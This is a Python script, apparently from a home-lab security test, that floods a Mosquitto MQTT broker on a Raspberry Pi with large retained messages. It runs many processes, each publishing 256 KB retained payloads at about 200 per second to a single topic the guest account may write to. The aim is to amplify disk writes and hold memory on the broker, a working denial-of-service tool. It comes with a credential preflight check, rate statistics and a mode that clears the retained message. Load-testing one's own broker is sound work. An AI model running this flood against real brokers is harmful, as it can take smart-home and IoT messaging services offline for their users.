#!/usr/bin/env python3
"""retained_message_flood.py — LAB USE ONLY. Runs on Mac, targets Pi mosquitto.

Vector 3/4: retained-message / persistence-write amplification (MQTT 3.1.1).

Why this bites THIS broker: persistence is enabled (mosquitto.conf:
`persistence true`), so every retained publish is kept resident in RAM, written
to the persistence DB on disk, AND replayed to every future subscriber of the
topic. The guest role may publish to exactly ONE literal topic
(smarthome/door/position), so this cannot spray many retained topics — but
hammering retained updates to that one topic forces repeated persistence writes
(disk-I/O amplification) and keeps a large retained payload permanently resident.
Multiple processes publishing retained to the same topic multiply that write
rate (improvement #1); they overwrite each other's retained value, which is fine
— the cost is in the writes, not the final value.

Cleanup: a retained message outlives this script. Run with CLEANUP=True to clear
it (empty payload + retain=True).

Password (improvement #2): $MQTT_GUEST_PASSWORD or prompted; never stored.
Stats (improvement #4): per-process retained writes/s.
Preflight (improvement #3): one MQTT 3.1.1 CONNACK check. NOTE: 3.1.1 cannot
confirm *publish* authorization (denied publishes are silently dropped).
"""

import getpass
import os
import signal
import ssl
import sys
import threading
import time
from multiprocessing import Event, Process

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP        = "192.168.0.16"
HOSTNAME         = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT             = 8883
USER             = "guest"
CA_FILE          = os.path.expanduser("~/mqtt-ca/ca.crt")

PUB_TOPIC        = "smarthome/door/position"   # guest: publishClientSend allowed
PROCESSES        = os.cpu_count() or 4         # retained-publisher processes
WORKERS_PER_PROC = 1                           # publisher threads per process
PAYLOAD_SZ       = 256 * 1024                  # 256 KB resident + rewritten each publish
RATE_HZ          = 200                         # retained publishes/sec per worker
KEEPALIVE        = 3600
QOS              = 1
CLEANUP          = False                       # True: clear retained, then exit
STATS_INTERVAL   = 5


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1) ───────────────────────────────────
def preflight(password, pub_topic):
    """Verify TLS + authentication (CONNACK) once before launching.
    MQTT 3.1.1 LIMITATION: publish authorization cannot be verified (denied
    publishes are silently dropped, no PUBACK reason code)."""
    state = {"conn": None}
    got = threading.Event()

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        got.set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not got.wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)
        print(f"[preflight] NOTE (MQTT 3.1.1): cannot confirm publish "
              f"authorization to {pub_topic}; denied publishes are silently "
              f"dropped. Relies on dynsec granting guest publishClientSend there.",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── CLEANUP (remove the retained message) ─────────────────────────────────
def clear_retained(password):
    c = make_client("retained-clear", password)
    c.connect(HOSTNAME, PORT, keepalive=KEEPALIVE)
    c.loop_start()
    info = c.publish(PUB_TOPIC, b"", qos=QOS, retain=True)   # empty+retain = delete
    info.wait_for_publish(timeout=10)
    time.sleep(0.5)
    c.loop_stop()
    c.disconnect()
    print(f"[cleanup] cleared retained message on {PUB_TOPIC}.",
          file=sys.stderr, flush=True)


# ── RETAINED-PUBLISHER WORKER ─────────────────────────────────────────────
def _retained_worker(password, stop, stats, payload):
    delay = 1.0 / RATE_HZ if RATE_HZ > 0 else 0
    c = None
    try:
        c = make_client("", password)
        c.connect(HOSTNAME, PORT, keepalive=KEEPALIVE)
        c.max_queued_messages_set(10)
        c.loop_start()
        while not stop.is_set():
            info = c.publish(PUB_TOPIC, payload, qos=QOS, retain=True)
            info.wait_for_publish(timeout=30)
            stats["ok"] += 1
            if delay:
                time.sleep(delay)
    except Exception:
        stats["failed"] += 1
    finally:
        if c is not None:
            try:
                c.loop_stop()
                c.disconnect()
            except Exception:
                pass


def _run_retained(proc_index, password, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    payload = b"R" * PAYLOAD_SZ
    stats = [dict(ok=0, failed=0) for _ in range(WORKERS_PER_PROC)]
    for s in stats:
        threading.Thread(target=_retained_worker, args=(password, stop, s, payload),
                         daemon=True).start()
    print(f"[proc {proc_index}] {WORKERS_PER_PROC} retained-publishers -> "
          f"{PUB_TOPIC} ({PAYLOAD_SZ // 1024} KB @ ~{RATE_HZ}/s).",
          file=sys.stderr, flush=True)
    last_t, last_ok = time.monotonic(), 0
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
        ok = sum(s["ok"] for s in stats)
        f = sum(s["failed"] for s in stats)
        now = time.monotonic()
        dt = now - last_t
        rate = (ok - last_ok) / dt if dt > 0 else 0
        print(f"[proc {proc_index}] writes={ok} failed={f} {rate:.0f} writes/s",
              file=sys.stderr, flush=True)
        last_t, last_ok = now, ok


# ── MAIN ────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    password = get_password()

    print("=" * 50, file=sys.stderr, flush=True)
    print(f" Target   : {BROKER_IP} (connecting as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Topic    : {PUB_TOPIC}", file=sys.stderr, flush=True)
    if CLEANUP:
        print(" Mode     : CLEANUP (clear retained, then exit)", file=sys.stderr, flush=True)
    else:
        print(f" Writers  : {PROCESSES} procs x {WORKERS_PER_PROC}  "
              f"{PAYLOAD_SZ // 1024} KB retained  QoS {QOS}  ~{RATE_HZ}/s each",
              file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    if not preflight(password, PUB_TOPIC):
        print("[ABORT] Fix network / cert / credentials.", file=sys.stderr, flush=True)
        sys.exit(1)

    if CLEANUP:
        clear_retained(password)
        sys.exit(0)

    stop = Event()
    procs = [Process(target=_run_retained, args=(i, password, stop)) for i in range(PROCESSES)]
    for p in procs:
        p.start()
    print(f"[active] retained flood running ({PROCESSES} procs). Ctrl+C to stop. "
          f"(retained msg persists — run CLEANUP=True to remove it)",
          file=sys.stderr, flush=True)
    try:
        while any(p.is_alive() for p in procs):
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Stopping...", file=sys.stderr, flush=True)
        stop.set()
    for p in procs:
        p.join(timeout=10)
        if p.is_alive():
            p.terminate()
